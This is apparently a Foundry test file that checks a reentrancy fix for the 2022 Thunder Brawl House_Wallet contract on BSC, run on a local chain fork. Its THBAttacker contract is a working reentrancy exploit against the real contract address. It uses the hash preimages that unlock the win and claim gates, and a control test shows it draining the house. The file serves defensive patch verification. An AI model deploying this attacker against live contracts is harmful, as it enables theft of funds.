// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Thunder Brawl (THB) House_Wallet reentrancy (BSC, Sept 2022).
//
// The fix (patch/fix.diff): claimReward() deletes winners[_ID][_player] right after the
// `== _amount` check, BEFORE the 2x transfer and the reward-NFT mint whose
// onERC721Received callback re-entered it (Checks-Effects-Interactions). The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/House_Wallet.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-09-THB_exp --match-path test/THB_patch.sol -vv

interface IHouseWallet {
    function winners(uint256 id, address player) external view returns (uint256);
    function claimReward(
        uint256 _ID,
        address payable _player,
        uint256 _amount,
        bool _rewardStatus,
        uint256 _x,
        string memory name,
        address _add
    ) external;
    function shoot(
        uint256 random,
        uint256 gameId,
        bool feestate,
        uint256 _x,
        string memory name,
        address _add,
        bool nftcheck,
        bool dystopianCheck
    ) external payable;
}

interface IERC721Balance {
    function balanceOf(address owner) external view returns (uint256);
}

IHouseWallet constant HOUSE = IHouseWallet(0xae191Ca19F0f8E21d754c6CAb99107eD62B6fe53);
IERC721Balance constant THBR = IERC721Balance(0x72e901F1bb2BfA2339326DfB90c5cEc911e2ba3C);

// Public preimages from the PoC (test/THB_exp.sol): sha256(abi.encode(X_WIN, NAME_WIN, ADD))
// == hashValueTwo (win gate in shoot), sha256(abi.encode(X_CLAIM, NAME_CLAIM, ADD)) ==
// hashValue (claim gate in claimReward).
uint256 constant GAME_ID = 1;
uint256 constant RANDOM = 12_345_678_000_000_000_000_000_000;
uint256 constant X_WIN = 2_845_798_969_920_214_568_462_001_258_446;
string constant NAME_WIN = "HATEFUCKINGHACKERSTHEYNEVERCANHACKTHISIHATEPREVIOUS";
uint256 constant X_CLAIM = 969_820_990_102_090_205_468_486;
string constant NAME_CLAIM = "WELCOMETOTHUNDERBRAWLROULETTENOWYOUWINTHESHOOTINGGAME";
address constant ADD = 0x6Ee709bf229c7C2303128e88225128784c801ce1;

/// The DeFiHackLabs attack from test/THB_exp.sol, moved into its own contract so it can
/// run against both versions.
contract THBAttacker {
    function run() external payable {
        HOUSE.shoot{value: 0.32 ether}(RANDOM, GAME_ID, false, X_WIN, NAME_WIN, ADD, true, true);
        uint256 _amount = HOUSE.winners(GAME_ID, address(this));
        HOUSE.claimReward(GAME_ID, payable(address(this)), _amount, true, X_CLAIM, NAME_CLAIM, ADD);
    }

    receive() external payable {}

    function onERC721Received(address, address, uint256, bytes calldata) external payable returns (bytes4) {
        uint256 _amount = HOUSE.winners(GAME_ID, address(this));
        if (address(HOUSE).balance >= _amount * 2) {
            HOUSE.claimReward(GAME_ID, payable(address(this)), _amount, true, X_CLAIM, NAME_CLAIM, ADD);
        }
        return this.onERC721Received.selector;
    }
}

contract THBPatchTest is Test {
    uint256 constant BET = 0.32 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xae191ca19f0f8e21d754c6cab99107ed62b6fe53.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 21_785_004);
        vm.label(address(HOUSE), "House_Wallet");
        vm.label(address(THBR), "THB_Roulette");
    }

    function _applyPatch() internal {
        vm.etch(address(HOUSE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched House_Wallet pays the single win out five times.
    function test_vulnerable_exploitDrainsHouse() public {
        uint256 houseBefore = address(HOUSE).balance;
        THBAttacker attacker = new THBAttacker();
        vm.deal(address(this), BET);
        attacker.run{value: BET}();

        emit log_named_decimal_uint("vulnerable: House_Wallet before", houseBefore, 18);
        emit log_named_decimal_uint("vulnerable: House_Wallet after", address(HOUSE).balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker BNB (from 0.32 bet)", address(attacker).balance, 18);
        emit log_named_uint("vulnerable: attacker THBR NFTs", THBR.balanceOf(address(attacker)));
        assertEq(THBR.balanceOf(address(attacker)), 5, "five reentrant claims");
        assertGt(address(attacker).balance, BET + 2 ether, "attacker drains the house");
    }

    /// The patched House_Wallet: the same attack reverts and the bankroll keeps its BNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 houseBefore = address(HOUSE).balance;
        THBAttacker attacker = new THBAttacker();
        vm.deal(address(this), BET);

        vm.expectRevert("ERC721: transfer to non ERC721Receiver implementer");
        attacker.run{value: BET}();

        emit log_named_decimal_uint("patched: House_Wallet before", houseBefore, 18);
        emit log_named_decimal_uint("patched: House_Wallet after", address(HOUSE).balance, 18);
        assertEq(address(HOUSE).balance, houseBefore, "house bankroll unchanged");
        assertEq(address(attacker).balance, 0, "attacker received nothing");
        assertEq(THBR.balanceOf(address(attacker)), 0, "no reward NFT minted");
        assertEq(HOUSE.winners(GAME_ID, address(attacker)), 0, "no win record left");
    }

    /// The patch keeps the game working: a winner is paid 2x once, gets the reward NFT, and
    /// the record is cleared so the same win cannot be claimed again.
    function test_patched_winnerPaidOnce() public {
        _applyPatch();
        address player = makeAddr("player");
        vm.deal(player, BET);

        vm.startPrank(player);
        HOUSE.shoot{value: BET}(RANDOM, GAME_ID, false, X_WIN, NAME_WIN, ADD, true, true);
        uint256 amount = HOUSE.winners(GAME_ID, player);
        assertEq(amount, BET - (BET * 38) / 1038, "win recorded (bet minus playerFee)");

        uint256 houseBefore = address(HOUSE).balance;
        HOUSE.claimReward(GAME_ID, payable(player), amount, true, X_CLAIM, NAME_CLAIM, ADD);
        assertEq(player.balance, amount * 2, "winner paid 2x");
        assertEq(address(HOUSE).balance, houseBefore - amount * 2, "house paid exactly once");
        assertEq(THBR.balanceOf(player), 1, "reward NFT minted");
        assertEq(HOUSE.winners(GAME_ID, player), 0, "win record cleared");

        // A second claim of the same win pays nothing.
        HOUSE.claimReward(GAME_ID, payable(player), amount, false, X_CLAIM, NAME_CLAIM, ADD);
        vm.stopPrank();
        assertEq(player.balance, amount * 2, "no second payout");
        assertEq(address(HOUSE).balance, houseBefore - amount * 2, "house unchanged by repeat claim");
        emit log_named_decimal_uint("patched: honest winner paid (2x 0.30828)", player.balance, 18);
    }
}
